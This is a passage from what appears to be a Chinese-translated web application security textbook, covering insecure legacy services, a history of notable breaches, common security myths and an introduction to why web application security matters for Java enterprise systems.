- 1 Sendmail是一种邮件传输代理，支持邮件投递和电子邮件通信。Sendmail使用SMTP或ESMTP等协议。服务器上运行的Sendmail服务，如果不需要身份验证，则是一个安全漏洞，因为它们可能导致垃圾邮件传播，并成为攻击者进入系统的入口点。

- 2 Finger is a protocol that provides status reports on a particular system or a particular user in a network. It was created to allow the system users requiring information on other users in the network. Finger has been used extensively by hackers and social engineers to glean information about a network and launch attacks against it. The Morris worm exploited overflow vulnerability in the finger protocol.

- 2 Finger是一种协议，用于提供网络中特定系统或特定用户的状态报告。它的创建目的是允许系统用户获取网络中其他用户的信息。Finger被黑客和社会工程师广泛用于获取网络信息并针对其发起攻击。Morris蠕虫利用了Finger协议中的缓冲区溢出漏洞。

- 3 Rsh, or Remote Shell, is a protocol that allows remote execution of commands as another user or another computer across a computer network. Rsh sends the password and other user credentials unencrypted across the network; therefore, it is considered a nonsecure protocol. Also, when a UNIX system has not been hardened, rsh allows an attacker to execute commands on the system and compromise it.

- 3 Rsh，即远程Shell，是一种协议，允许在计算机网络中以另一个用户或另一台计算机的身份远程执行命令。Rsh以未加密的方式在网络上发送密码和其他用户凭据；因此，它被视为不安全的协议。此外，当UNIX系统未加固时，rsh允许攻击者在系统上执行命令并破坏它。





#### 2.3.3 20世纪90年代

20世纪90年代，互联网安全事件大幅增加。新的攻击和新的漏洞利用不断被发现。黑客工具和信息变得易于获取。在此期间，互联网的普及也更加广泛。20世纪90年代出现的新趋势是针对金钱获利和金融盗窃的攻击开始兴起。20世纪90年代出现了电子邮件病毒、互联网蠕虫，以及我们所知的网络钓鱼现象。一次著名的网络钓鱼攻击是凯文·米特尼克攻击，攻击者凯文·米特尼克利用IP欺骗和不安全服务入侵系统，窃取了20,000张信用卡号码。米特尼克因其行为被捕并入狱，但他的支持者最终以此为由篡改了几个流行的网站。俄罗斯黑客入侵花旗银行系统，从客户账户转移了超过1000万美元。

#### 2.3.4 2000年代至今

2000年代经历了大量简单和复杂的攻击，每次攻击都在资源和声誉方面对组织造成严重损害。雅虎、亚马逊和微软因一群攻击者策划针对这些网站的集中攻击而导致拒绝服务攻击，被迫离线。2000年代也见证了网络钓鱼现象的兴起，其中伪装成PayPal、eBay和亚马逊等合法网站的欺诈电子邮件被发送给多名毫无戒心的电子邮件收件人，这些收件人在点击电子邮件中的链接或根据电子邮件中指定的内容提供数据后，其账户信息被窃取，使攻击者能够访问财务和其他敏感信息。网络钓鱼还以另一种方式进行，即攻击者向毫无戒心的电子邮件收件人发送电子邮件，冒充银行或贷款机构，并成功获取信用卡信息和账户信息。过去几年中，我们也看到了僵尸网络的兴起。蠕虫和病毒在此期间变得更加隐蔽和复杂。Sobig是最恶劣的电子邮件蠕虫之一；它是一种大规模发送、具备网络感知能力的蠕虫，会将自身发送到在某些文件中找到的所有电子邮件地址。

* 拒绝服务攻击是攻击者试图利用漏洞，使系统无法为合法用户服务的行为。拒绝服务攻击会影响系统对合法用户的可用性。
† 蠕虫是一种自我复制的计算机程序，通过网络传播。蠕虫本质上是设计用来利用操作系统或Web服务器、应用服务器、数据库等软件平台中漏洞的利用代码。蠕虫与病毒的区别在于，它可以独立运行，不具备病毒的寄生特征（病毒需要父文件来感染和运行）。防御蠕虫的最佳方法是定期应用应用程序和操作系统供应商提供的补丁。
‡ 病毒是一种在计算机中从一个文件传播到另一个文件的计算机程序。病毒将自身附加到可执行文件上，然后传播到计算机中的所有文件。病毒传播需要较多的人为交互。病毒通常通过电子邮件、USB驱动器以及CD或软盘等受感染媒介在网络中传播。防御病毒的最佳方法是使用带有更新病毒特征码的防病毒软件。
§ Sobig是一种大规模发送邮件的蠕虫，其电子邮件附件中包含自我复制代码。一旦蠕虫下载到计算机中，它就会从特定文件中搜索硬盘上的电子邮件，并将其发送给每一个地址。该病毒具有多态性，以避免被防病毒软件检测到。Sobig蠕虫的一个变体甚至在计算机上安装了代理软件，允许将计算机用作垃圾邮件发送者的后门。Sobig的目标是Windows用户。

SQL Slammer也是一种严重的蠕虫，它利用了Microsoft SQL Server中的'缓冲区溢出'漏洞，导致拒绝服务状况。最重大的一次入侵发生在2007年，当时美国连锁商店TJ Maxx被黑客入侵，据称4600万张信用卡和借记卡被盗。黑客能够通过一个不安全的无线接入点进入TJ Maxx连锁店的一家门店，然后进入TJ Maxx的企业系统。支付处理商CardSystems也以类似方式遭到入侵。CardSystems的入侵事件还导致超过4000万张信用卡号码被盗。CardSystems未能保护其网络并更新防病毒定义，这导致了入侵事件的发生。随着我们接近当前场景，出现了多起Web应用程序攻击案例。SQL注入是最具破坏性的攻击之一，攻击者以数据库为目标（这很可以理解，因为数据库存储着对攻击者来说极其宝贵的信息）。发生过多起SQL注入攻击，这些攻击是由糟糕的数据库输入验证以及未打补丁的操作系统、应用程序和数据库平台引起的。MySpace攻击是Web应用程序攻击的典型案例之一。MySpace网站遭到名为Samy的聪明用户触发的跨站脚本攻击，被迫关闭了超过12小时。发现包括巴克莱银行和美国运通在内的多家银行易受Web应用程序攻击。发现Google的Gmail和Google Apps易受跨站脚本和跨站请求伪造攻击。我们将在第3章详细讨论这些攻击类型，并在本书余下部分详细探讨Web应用程序安全。

阅读关于互联网上网络犯罪和安全事件演变的前几段后，人们很容易看出一些共同点——即多年来这些攻击的原因，尽管这些事件随时间而变化和演变。攻击者能够渗透并成功攻击配置不当或未打补丁的系统。攻击者成功利用了这样一个事实：组织防御措施中的一次失误就可能使其暴露于攻击之下。凯文·米特尼克攻击、TJ Maxx入侵、MySpace Samy蠕虫——所有这些都是组织失误和疏忽的结果。这再次强调，安全不是一次性的练习，而是一个持续且不断演变的过程，要求组织和个人以全面且有条理的方式对待它。

### 2.4 安全——神话与现实

我们已经探讨了一些安全的基本概念及其必要性和动机。现在让我们探讨安全的另一个重要方面。像一切事物一样，安全是一个广泛讨论的话题，和任何广泛讨论的话题一样，安全也有其自身的神话，有些部分源于不成熟的传闻，另一些则是出于便利而形成的。我们将讨论的安全神话如下：

- 不存在内部威胁。
- 黑客攻击非常困难。
- 地理位置是防黑客的。
- 一种设备可防范所有威胁。

#### 2.4.1 不存在内部威胁

内部人员是数据盗窃和其他针对组织关键信息攻击的最大来源之一。内部人员可能比外部黑客更危险，因为内部人员可以访问信息，并可能通过泄露不应披露的数据，或通过执行未经授权的漏洞扫描和利用来使网络瘫痪，从而对组织造成破坏。不满的员工、企业间谍，或者单纯粗心大意且无恶意的员工，也可能导致组织丢失其信息资产。一些著名的内部信息攻击案例包括North Bay和UBS PaineWebber。在North Bay案例中，前应付账款职员Jessica Quituga利用其对North Bay会计系统的访问权限，开出了超过120张支付给她自己和其他人的支票。她认罪两项欺诈罪，被判处监禁并处以25万美元罚款。另一起内部攻击案例发生在UBS PaineWebber，其中一名不满的UBS PaineWebber系统管理员Roger Duronio在公司网络中植入了一个*逻辑炸弹*，该炸弹将删除公司主机服务器上的所有文件。这影响了2000台服务器，UBS超过400家分支机构在2002年离线，给UBS造成了超过300万美元的损失。45%的组织和政府机构报告称，未经授权的内部人员访问了他们的网络。超过60%的员工认为，他们的同事而不是黑客对其身份信息和个人数据构成最大威胁。

并非所有内部威胁都由不满或恶意的员工造成。对组织信息资产的某些攻击是由粗心大意的员工或不了解组织信息安全政策的员工造成的。根据2005年McAfee的一项调查，51%的人将自己的设备（包括iPod和手机）连接到工作笔记本电脑。其中超过60%的人在工作电脑或笔记本电脑上存储个人文件和内容。18%的人从互联网下载内容，增加了特洛伊木马、病毒和其他恶意软件进入工作环境的风险。62%的人承认不了解其组织的安全政策。几名员工允许家庭成员使用他们的工作笔记本电脑上网或玩游戏。使用笔记本电脑在家上网的员工可能没有内容过滤或受限的互联网访问，从而使他们的机器暴露于来自互联网的恶意软件之中。

#### 2.4.2 黑客攻击非常困难

这是人们对黑客攻击最常见的误解之一。正如我们已经看到的，当今是信息时代。我们需要的一切都触手可及。借助互联网，信息交换和知识转移变得极其简单。如果黑客Bob针对操作系统平台编写了利用代码，那么不久之后，信息就会传遍全球，许多人将使用Bob的技术和利用代码对全球系统发起攻击。所有这些人都不是真正的黑客。

> * 逻辑炸弹是插入软件中的一段恶意代码，在触发特定事件或一系列事件时执行恶意操作。





他们是脚本小子，使用由资深黑客编写的脚本对系统发起自己的攻击。脚本小子实际上构成了所谓黑客社区的大多数。他们并非我们想象中那些坐在一流实验室里编写漏洞利用代码的超级黑客天才；他们只是对黑客感兴趣、边做边学技能的普通人。并非他们全都怀有恶意，但他们的好奇心可能会给组织造成重大问题，包括财务损失或停机。漏洞利用代码非常容易找到。像 Metasploit 这样的框架可免费下载，用于攻击网络设备、操作系统、应用程序和数据库。Metasploit 甚至提供一个名为 autopwn 的自动化攻击功能。因此，你可以轻松配置 Metasploit 对数据库运行自动化攻击，而你则出去吃午饭。等你回来时，很可能已经入侵了系统并获得了访问权限。除此之外，互联网上充斥着针对黑客和破解者的材料。虽然许多文章是出于学术兴趣撰写的，并且确实帮助主动的安全专业人员利用这些信息保护其 IT 基础设施，但这些信息对攻击易受攻击的系统来说也极其宝贵。像 milw0rm 这样的网站提供关于如何利用系统漏洞的详细视频。

我们还需要探讨“黑客攻击并不困难”这一说法的另一个原因。这基本上归结为人为错误。应用程序开发变得非常容易，当今世界越来越多的人在开发应用程序。人类难免会犯错，这导致代码编写质量差，从而允许攻击者编写一些简单的漏洞利用代码来利用漏洞。2008 年，时任总统候选人参议员贝拉克·奥巴马的网站被黑客攻击后，有人问黑客是如何做到的，他回答说他利用了一些编写糟糕的 HTML 代码。他所实施的攻击确保了所有发往奥巴马网站的请求都被指向他的对手。就这么简单。我们将在第一部分后面探讨更多专门涉及 Web 应用程序安全的谬误。

#### 2.4.3 地理位置是黑客防线

这是另一个流行的安全谬误，坦白说，这相当可笑。许多人认为，仅仅因为他们或其组织位于世界某个特定地区，就能免受攻击者侵害。他们认为只有美国和欧洲部分地区受安全问题严重影响。现实却截然不同。随着亚太地区高速互联网的兴起，这些地区的僵尸网络活动呈现出令人震惊的上升趋势。像 SQL Slammer 和 Sobig 这样的互联网蠕虫对世界各地造成了严重破坏。尽管由于美国和欧洲的互联网普及率较高，这些攻击获得了更多关注，但任何连接到互联网（几乎是整个世界）的地区都无法免受安全事件的影响。程度可能有所不同，对风险的认识和了解也可能有所不同，但攻击并未真正消失，安全在世界各地仍然是一个严重的问题。

#### 2.4.4 一台设备防护一切

我们从纵深防御中可以学到的一个重要教训是，单一设备或单一产品无法单方面保护组织的信息资产免受所有威胁。许多人认为，因为部署了防火墙，就不需要防病毒解决方案或不需要进行补丁管理。只有当员工真正实践并遵循纵深防御概念时，组织才是安全的。过度依赖单一设备或单一流程可能会造成极大危害。拥有防火墙并不意味着不需要防病毒解决方案，也不意味着敏感信息无需加密。正如我们将在后面探讨的那样，安全是一个持续且不断改进的过程。它是技术、流程和教育的结合，一个从不妥协的全面安全计划具备所有正确的要素。

### 2.5 总结

我们强调了安全的必要性，并解释了互联网的增长、信息的数字化、黑客和攻击者的成熟以及法律要求如何导致对信息安全日益增长的需求。我们探讨了安全的动机，并深入探讨了组织和个人为何有动机确保其关键信息资产的安全。声誉是安全的主要动机因素。由于安全事件导致声誉受损，对一个实体来说可能是灾难性的。财务损失以及法律和合规要求是安全的其他关键动机因素。

然后，我们探讨了一些基本安全概念，并了解了 CIA 三要素，即机密性、完整性和可用性三要素。此后，我们考虑了这样一个事实：为了保护信息资产，必须在机密性、完整性和可用性要求的级别之间进行权衡。然后，我们简要探讨了风险概念，并涉及了风险的基本要素，主要是漏洞和威胁。在对风险有基本了解后，我们强调了纵深防御的概念，并强调分层安全方法优于单一设备或技术防护来保护组织的信息资产。

此外，我们讨论了塑造信息安全世界的各种安全事件和攻击，并描述了黑客攻击的演变以及当前的攻击情景。

最后，我们详细阐述了围绕安全存在的一些谬误，并就当今世界存在的谬误和现实进行了讨论，参考了信息安全。

## 第 3 章

## Web 应用程序安全简介

信息或许是任何组织最重要的资产。在当今高度互联的世界中，Web 在信息交换中发挥着关键作用。Web 应用程序每天通过互联网高速公路促进数百万笔涉及敏感信息的业务交易。网络犯罪分子已经了解了 Web 应用程序的威力，并且在技术上擅长访问这些应用程序存储、处理或传输的敏感信息。因此，这些 Web 应用程序始终处于受攻击状态，攻击者不断利用 Web 应用程序漏洞窃取敏感信息以谋取自身经济利益。Web 应用程序安全当务之急，因为 Web 应用程序在全球范围内不断成为重大安全漏洞的受害者，并且这一趋势可能会持续。本章深入探讨了强大 Web 应用程序安全实践的原因，以及组织和个人在保护 Web 应用程序时面临的挑战。本章还讨论了几个塑造 Web 应用程序安全演变的 Web 应用程序安全事件。

### 3.1 企业中的 Web 应用程序

#### 3.1.1 什么是 Web 应用程序？

Web 应用程序可以简洁地定义为在 Web 服务器上执行，并通过桌面或设备上的 Web 浏览器应用程序通过互联网或内联网访问的应用程序。Web 应用程序本质上是一种软件应用程序，由浏览器支持的语言（例如，HTML、JavaScript、Java）为浏览器编写，并依赖于常见的 Web 浏览器来呈现可执行的应用程序。任何 Web 应用程序架构的简单表示如图 3.1 所示。

使 Web 应用程序运行的三个主要组成部分是：



![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_64_0.png)

图 3.1 基本 Web 应用程序架构。

- 1. 服务器上的 Web 应用程序
- 2. 客户端上的浏览器应用程序
- 3. 服务器上的数据库应用程序

Web 应用程序本质上是一组静态和/或动态生成的 Web 页面，允许应用程序的用户执行特定任务。与传统的桌面应用程序不同，Web 应用程序可以从任何地方访问，不受地理边界限制，这些应用程序的用户应能够从任何地方访问信息。最常用的 Web 应用程序示例包括电子邮件客户端（用于接收、处理和发送电子邮件的软件）、联系人管理系统（用于保存业务联系人详细信息的软件）、网上银行和股票/股份交易系统、社交网络应用程序等等。

#### 3.1.2 Web 应用程序的无处不在

Web 和互联网在 20 世纪 90 年代初引入世界。互联网已成为几乎所有活动日常生活的一部分，几乎人人都在使用——不论背景和年龄。Web 对信息搜索、通信、购物以及接收和提供服务的深远影响，对 Web 的最终用户产生了深远的影响。这正是 Web 证明其对于专业、个人和社区导向活动不可或缺的方式。Web 应用程序在企业中日益重要，因为互联网和 Web 正在成为全球进行业务交易的事实上的媒介。Web 应用程序能够执行企业、专业人士甚至普通大众所期望的几乎任何可想象的任务。它们能够促进最简单的任务，例如搜索特定信息，也能够执行高度复杂的操作，这些操作是日常关键个人和组织活动的基石。

Web 应用程序的这种能力使得 Web 本质上无处不在，因此，使企业、专业人士、组织、政府甚至个人能够将自身定位于 Web 环境。世界上几乎所有顶级商业机构、政府部门、教育机构、科学和研究组织等等都拥有主要的 Web 形象。即使是中小企业、教育机构、服务提供商以及地方州和国家的半政府组织和非政府组织，现在也被 Web 媒介所吸引，因为 Web 现在提供了一个真正无处不在的信息交换和业务交易媒介。

#### 3.1.3 Web 应用程序技术

Web 应用程序可以使用各种编程环境并在许多平台上开发和部署。Java、C/C++、.NET、Perl、Python、PHP 等众多编程环境，结合工具和框架，能够为组织的需求和要求创建 Web 应用程序。

目前用于开发和部署 Web 应用程序的一些突出和关键技术包括来自 Microsoft 的 ASP 和 .NET，以及来自 Sun Microsystems 的 Java 和 Java EE（或 J2EE）。针对这些各个技术的众多工具和框架使 Web 开发人员能够开发、测试和部署 Web 应用程序。

#### 3.1.4 Java 作为主流 Web 应用程序技术

Java 和 Java Enterprise Edition（Java EE）技术构成了企业世界中创建 Web 应用程序最大且最常用的技术。在行业联盟和社区的支持和推动下，Java Platform Enterprise Edition 已被证明是企业应用程序的首选解决方案。有许多令人信服的因素可以归因于 Java Enterprise Edition 作为企业和其他组织首选平台的流行程度和优先性。其中一些如下：

- 开放标准——简单性和选择自由是宗旨。Java 是免费开源的，其众多优势包括初始成本、总拥有成本、可靠性、可用性、支持和流行程度。对于每项优势，Java 的得分都高于其直接竞争对手。
- 与系统和流程的兼容性——Java 被创建为平台无关，Java 虚拟机的概念试图确保代码在多个系统（硬件）和多个操作环境中以相同的方式运行。
- 与大型机、ERP 和其他旧系统的集成——得益于 Java 免费、开源且由 Java 社区流程驱动，Java 在采用、平台和应用视角方面已发展得非常广泛。库和 API（例如资源适配器）已发展起来，以帮助集成现有的大型机、ERP 和其他旧系统。
- 平台独立性——在开发和部署方面，Java 已成为大众的明确选择。平台无关的属性允许开发人员将 Java 选为开发、测试和部署的首选平台。
- 可扩展、可用且强大——新的 Java Platform（Java EE）以可扩展、可用、可管理和强大的平台而闻名，一直是企业应用程序开发的选择。大多数 B2B 和 B2C 公司都使用 Enterprise Java 开发和部署了其 Web/企业应用程序。
- 安全——从字节码到应用程序域，从编程式安全到声明式安全，从基本身份验证到数据加密，Java 为 Web 和企业应用程序提供了安全的环境。

### 3.2 为什么需要 Web 应用程序安全？

我们已经讨论了信息安全的必要性并解释了其动机。我们还讨论了风险和纵深防御的概念。在本章中，我们拟将重点放在 Web 应用程序安全的各个方面。我们将基本上在本章中探讨 Web 应用程序安全的必要性。作为这一前奏，重要的是我们要了解组织的信息安全实践，然后在考虑组织信息安全态势的前提下探讨 Web 应用程序安全的必要性。

#### 3.2.1 组织信息安全一瞥

组织是一个多细胞机制，包含多个部门。无论大小，任何组织在其运营中都有几个需要发挥作用的功能。早期，组织是实体性质的。现代组织已蜕变为安全意识实体。当今的组织已演变为计算机化实体。它们现在运行多个 Web 应用程序、旧版应用程序和数据存储库。这些组织中的数据以多种形式存储，遍布不同地理位置。不利的安全事件影响了世界各地的组织，为此它们制定了适当的安全策略来帮助保护数据安全。作为信息安全的一部分，我们已经探讨了纵深防御的概念。现在让我们来看看组织信息安全的视角。它包括以下内容：

- 物理安全
- 网络安全
- 主机安全
- 应用程序安全

图 3.2 说明了组织信息安全实践和纵深防御的概念。

##### 3.2.1.1 物理安全

组织安全的第一个方面是物理安全。这是组织为防范物理威胁而采取的保护策略和实施。例如，银行会在周边配备安保人员，并在银行内外的各个位置运行闭路电视摄像头。银行可能还会配备访问控制卡和生物识别设备，以确保只有授权人员才能进入数据中心或金库等敏感区域。银行自然希望确保其免受盗贼、恐怖分子和其他反社会分子等物理威胁的侵害。物理安全随着时间的推移而成熟，大多数需要强大物理安全计划的组织通常已建立起成熟的物理安全计划。

##### 3.2.1.2 网络安全

直到 20 世纪初，网络安全和主机安全一直是几个组织的主要关注点。网络极易受到攻击，并且发生了多起网络入侵事件，这些事件经常困扰着组织。尽管当前的网络状态并非对攻击和事件免疫，但网络安全多年来已大大成熟。防火墙和入侵防御系统（IPS）等设备已成为中小型组织的标准部署。事实上，这些设备已变得如此流行，以至于几家家用网络设备（如路由器）也配备了防火墙功能。这些设备内置了多种智能功能。例如，诸如有状态检测之类的设备



![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_67_0.png)

图 3.2 组织信息安全架构——纵深防御。

防火墙可以跟踪连接状态，并丢弃来自先前未属于已建立连接的 IP 的数据包。早期，简单的数据包检测防火墙曾受到 SYN 洪水攻击或 SYN-FIN 攻击的欺骗，其根源在于防火墙未能捕获状态。现代防火墙甚至在设备中内置了防病毒和内容过滤功能。网络入侵防御系统（NIPS）现在能够基于内置攻击签名过滤网络流量。在某些情况下，NIPS 甚至会执行行为分析，过滤出任何不符合网络正常行为的流量，而不会触发多次误报。*

* 误报是指被漏洞扫描器或入侵防御系统检测为攻击，但实际上并非攻击或漏洞的那些漏洞或攻击。有时，入侵防御系统无法区分合法流量和攻击流量。

##### 3.2.1.3 主机安全

主机安全是关注操作系统的概念。多年来，操作系统级别的安全也经历过多次攻击，并且这一趋势仍在继续。操作系统是多种互联网病毒、蠕虫和一般恶意软件的攻击目标，但有多种方法可以确保操作系统受到保护。尽管这并非修复操作系统安全漏洞的理想方式，但有效的操作系统补丁管理仍然是防范旨在利用系统漏洞的代码的最佳方法之一。操作系统供应商根据针对操作系统平台发起的最新攻击发布补丁。微软作为世界上使用最广泛的操作系统，每月会发布多个补丁。事实上，微软发布补丁的这一周期广为人知地被称为“*Patch Tuesday*”。确保关键安全补丁被下载并在所有系统中持续测试和应用的组织，可确保其系统免受利用风险和控制风险。事实上，全球范围内对系统的大多数攻击都是由于操作系统补丁不一致且不及时造成的。

防病毒解决方案是另一种标准保护机制，可保护计算机免受病毒、蠕虫、特洛伊木马和其他恶意软件的侵害。多年来，防病毒解决方案已经成熟，许多防病毒应用程序供应商提供各种解决方案。赛门铁克、麦咖菲、趋势科技等供应商在该领域已有多年历史，并见证了组织和个人对防病毒应用程序的持续增长和采用。关于防病毒解决方案需要考虑的最重要因素是持续更新病毒签名的要求。每天都会发布新的病毒、特洛伊木马和蠕虫，每个防病毒应用程序供应商都会对这些恶意软件进行研究并发布签名以防范它们。这些病毒的签名需要安装在所有使用防病毒解决方案保护的系统上；否则，这些系统将不断面临来自互联网的新病毒、蠕虫和恶意软件的威胁。

可以为操作系统部署多种其他保护措施。基于主机的防火墙和*基于主机的入侵防御系统（HIPS）*提供了分层安全性。在某些情况下，基于主机的防火墙和 HIPS 可防范*零日攻击*，这些攻击可能未被防病毒应用程序检测到，或可能尚未打补丁。多年来，操作系统和主机安全已经成熟，注重信息安全的组织拥有大量资源、工具和最佳实践可供部署和实施，以确保安全的这一方面得到充分覆盖。

##### 3.2.1.4 应用程序安全

如今，应用程序和数据库受到的攻击比任何其他领域都多。尤其是 Web 应用程序，因其面向互联网并因此更容易暴露于攻击，而成为攻击者的首选目标。Web 应用程序安全有两个方面——配置和部署。

Web 应用程序安全的配置方面在很多方面与网络和基于主机的安全相似。它关注托管 Web 应用程序及其数据库的基础设施。典型的 Web 应用程序通常由 Web 服务器和数据库服务器组成。Web 应用程序安全的配置方面关注包含 Web 应用程序及其依赖项的基础设施的安全性。例如，假设一个配置：Java Web 应用程序部署在 Apache Tomcat 服务器上，并与托管在 MySQL 数据库服务器上的数据库进行交互。在此类环境中，Web 应用程序安全的配置方面主要涉及确保 Tomcat Web 服务器和 MySQL 服务器已打补丁、确保对这些服务器的管理访问具有复杂密码保护、*加固*这些服务器、仅根据需要限制服务、确保已启用日志记录且这些设备正在记录关键信息以及其他配置问题。这基本上构成了应用程序安全的一个方面。尽管 Web 应用程序的安全配置相当简单直接，但这是一项极其重要的活动。这是因为有多种最佳实践、指南和供应商发布的标准可供立即使用。一家认真保护其敏感信息免受攻击的组织，可以相当容易地实现 Web 应用程序的安全配置。

* Patch Tuesday 是每月的第二个星期二，微软会在这一天为操作系统、Internet Explorer、Microsoft Office 及其开发产品（SQL Server 和 Visual Studio）发布补丁。

† 零日攻击是指在任何其他人知晓之前利用操作系统或应用程序漏洞的攻击。某些零日攻击会在操作系统或应用程序发布当天，甚至在实际发布前几天就攻击操作系统和应用程序。零日攻击通常不会被防病毒应用程序检测到，也不会打补丁，因为防病毒供应商和操作系统或应用程序供应商不会知道该漏洞利用。这些攻击由 HIPS 或基于主机的防火墙防范，这些防火墙旨在检查计算机用户的行为并过滤不符合用户行为模式的流量。

Web 应用程序安全的另一个方面是安全 Web 应用程序的开发方面。这一领域与网络和主机安全以及 Web 应用程序安全的配置方面有很大不同。由于困扰该领域的大量攻击且每天都在增加，这一领域获得了大量关注。我们在此的目标是关注安全 Java Web 应用程序的开发领域，并详细介绍构建安全 Java Web 应用程序及其安全性测试的方法。在了解构建安全 Web 应用程序所面临的挑战之前，首先有必要了解为什么需要 Web 应用程序安全。

#### 3.2.2 Web 应用程序安全的必要性

Web 应用程序的不安全性是一个日益令人担忧的问题。已有多起 Web 应用程序被攻破的案例，给全球组织造成了重大损失。让我们探讨一些当今凸显 Web 应用程序安全必要性的原因：

- 企业场景中 Web 应用程序的普遍性
- Web 应用程序——开发平台的多样性
- 成本节约
- 声誉和客户保护

##### 3.2.2.1 企业场景中 Web 应用程序的普遍性

全球越来越多的组织正在认识到互联网的力量。Web 使客户和供应商能够更加紧密地联系，货物和服务交付的运营管理已变得简单。我们之前已经探讨过，Web 已经从一组 Web 页面发展为复杂的 Web 应用程序，这些应用程序可以将复杂的操作分解为非常简单的片段。企业场景中 Web 应用程序的普及导致大量敏感数据通过互联网交换。信用卡信息、社会安全信息、税务和财务信息以及健康记录都在 Web 上广泛交换。尽管这为企业和企业家带来了巨大的好处，但也导致黑客和攻击者将 Web 视为主要攻击目标。攻击者发现，获取敏感信息的最佳方式是攻击 Web 应用程序和数据库，因为它们最接近数据所在的位置

* 设备或操作系统的加固是指对其进行配置，以确保禁用所有不必要且不安全的服务（这些服务通常是操作系统或设备默认配置的一部分）。这样做是为了防止这些不安全服务固有的漏洞显现。




对它们来说非常宝贵。在过去几年中，世界目睹了Web应用程序攻击事件的惊人上升，这种趋势似乎丝毫未减。

##### 3.2.2.2 Web应用程序开发多样性

如今，Web应用程序开发任务不再像以前那样复杂。Web应用程序开发人员无需了解或处理互联网互连、TCP/IP或RMI的复杂细节即可创建Web应用程序。有几个平台可用于创建Web应用程序。Java、ASP.NET和PHP是几个突出的Web开发和运行时平台。这些平台中的每一个都提供服务器端和客户端技术，这些技术也用于Web应用程序开发。Web开发平台的服务器端和客户端技术也用于交互式和丰富Web应用程序的开发。

多年来，这些平台和技术变得越来越简单且对开发人员友好。所有这些平台上可用的新框架和自定义库确保了任何开发人员都能快速开发和部署Web应用程序。由于组织面临严重的时间和资源限制，很少编写全新代码来开发Web应用程序。框架和自定义库被用于简化Web应用程序开发并为其提供基础。正如我们在许多其他事情中看到的那样，速度很少带来安全性；尽管这些框架和库在Web应用程序功能方面的开发和部署中非常方便，但它们有时在安全性方面存在固有缺陷。

另一个可能的安全问题源于开发人员在开发Web应用程序时使用第三方或行业框架及其他组件配合自定义代码。开发人员需要开发并保护这些多样化元素，作为开发安全Web应用程序的一部分。使用大量框架以及现有代码和第三方组件与库的组合进行开发，可能导致代码变得非常复杂。这些组件的使用及其与其他组件的交互行为可能导致意想不到的后果。

##### 3.2.2.3 成本节约

许多人认为保护Web应用程序是一件昂贵的事情。Web应用程序安全涉及多个成本因素，例如安全开发成本、安全编码实践和安全代码审查；应用程序漏洞评估显然既昂贵又耗时。然而，事实远非如此。企业场景中有几个例子证明，从零开始开发安全应用程序比在部署后修复它更便宜。

让我们现在考虑一下安全漏洞的成本。首先，安全漏洞最大的成本之一与声誉受损有关，当组织未能保护其数据并陷入漏洞泥潭时就会发生这种情况。当包含McAfee HackerSafe认证的网站被黑客攻击时，HackerSafe的声誉受到了损害。图3.3是一个流行互联网网站的截图，其中包含McAfee HackerSafe网站被黑客攻击的详细信息。加州大学伯克利分校最近卷入了一起事件，在该事件中，大学健康记录数据库遭到攻击，超过160,000名学生的身份信息被泄露。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_71_0.png)

图3.3 关于McAfee HackerSafe网站被黑客攻击的互联网博客。

据说攻击者使用SQL注入攻击从UCB的数据库窃取信息。我们将在第5章详细讨论SQL注入和其他常见Web应用程序漏洞及攻击向量。

安全漏洞的另一项成本是随之而来的罚款和其他法律制裁。当实体被视为疏忽大意并成功遭到入侵时，将面临高额罚款和严厉的法律制裁。例如，如果一个商家组织在存储、处理或传输信用卡数据且不符合PCI-DSS（支付卡行业数据安全标准），Visa、MasterCard、Amex等支付品牌将对在违规日期未遵守标准要求的商家处以多项罚款。TJ Maxx是一家遭遇大规模卡片泄露的零售商，超过4500万张信用卡信息被泄露，该公司被处以超过4000万美元的罚款，由Visa和其他卡处理公司及发卡银行处罚。据报道，2006年，Visa处以高达460万美元的罚款，相比2005年的340万美元大幅上升，这些罚款是针对不符合PCI标准的组织处以的。

##### 3.2.2.4 声誉与客户保护

我们已经探讨了声誉成为信息安全和Web应用程序安全关键驱动力的原因。我们还讨论了组织或其品牌的声誉可能因安全漏洞而受到不利影响。HackerSafe被黑客攻击或发生安全漏洞就是一个典型例子。一些由McAfee HackerSafe认证的网站被黑客攻击，且此信息在互联网上广泛传播。这给HackerSafe造成了巨大的品牌价值损失。事实上，在CardSystems（美国一家主要的信用卡处理公司）报告超过4000万张信用卡信息泄露后，MasterCard报告称消费者使用MasterCard卡的情况下降了40%。MasterCard信用卡和借记卡使用量下降的原因是CardSystems是全球主要的MasterCard信用卡和借记卡处理商之一，CardSystems持卡人信息泄露导致MasterCard客户对该品牌失去了很大信心。

* SQL注入是一种Web应用程序攻击，攻击者将精心构造的SQL查询输入到Web应用程序的输入字段中，导致易受攻击的Web应用程序泄露敏感数据库信息。我们将在第5章详细讨论SQL注入。
† 关于包含HackerSafe网站被黑客攻击的文章—http://www.informationweek.com/news/Internet/showArticle.jhtml?articleID=205600099。

### 3.3 Web应用程序事件

此前，我们讨论了Web如何从一组静态网页演变为在各种平台上运行的多个Web应用程序的复杂结构。现在让我们探讨影响这一维度的威胁。

我们已经指出，Web应用程序是全球攻击的新焦点。随着互联网的普及以及使用Web的人员和组织数量增加，对这些应用程序的威胁也随之增加。攻击者开始关注开发不良的Web应用程序并利用它们，导致数百万美元的损失以及声誉和消费者信心的丧失。

当今的攻击者追求信用卡号码、社会安全号码和客户信息等有价值的信息。他们最有可能通过利用Web应用程序来找到这些数据，因为这些应用程序位于Web上，并且每天被数百万人使用。攻击者通过入侵银行Web应用程序或股票交易Web应用程序可以获得大量有价值的信息。他们可能通过入侵电子商务门户和其他商家门户来获取有价值的财务信息。通过入侵社交网络网站和其他此类网站可以窃取身份信息。*Hacktivists*是另一类需要应对的攻击者。这些个人并不追求金钱和身份信息，而是以能够瘫痪或篡改网站为傲。黑客活动家还黑客攻击网站和Web应用程序，以对政府或其他公共机构采取反现有立场。

让我们现在来看一些安全漏洞事件，这些事件造成了巨大的金钱、声誉和法律麻烦损失。

- 早期的Web应用程序攻击之一是2000年对Yahoo!发起的分布式拒绝服务攻击。Yahoo的Web服务器受到来自多个来源的请求轰炸，导致其网站瘫痪。

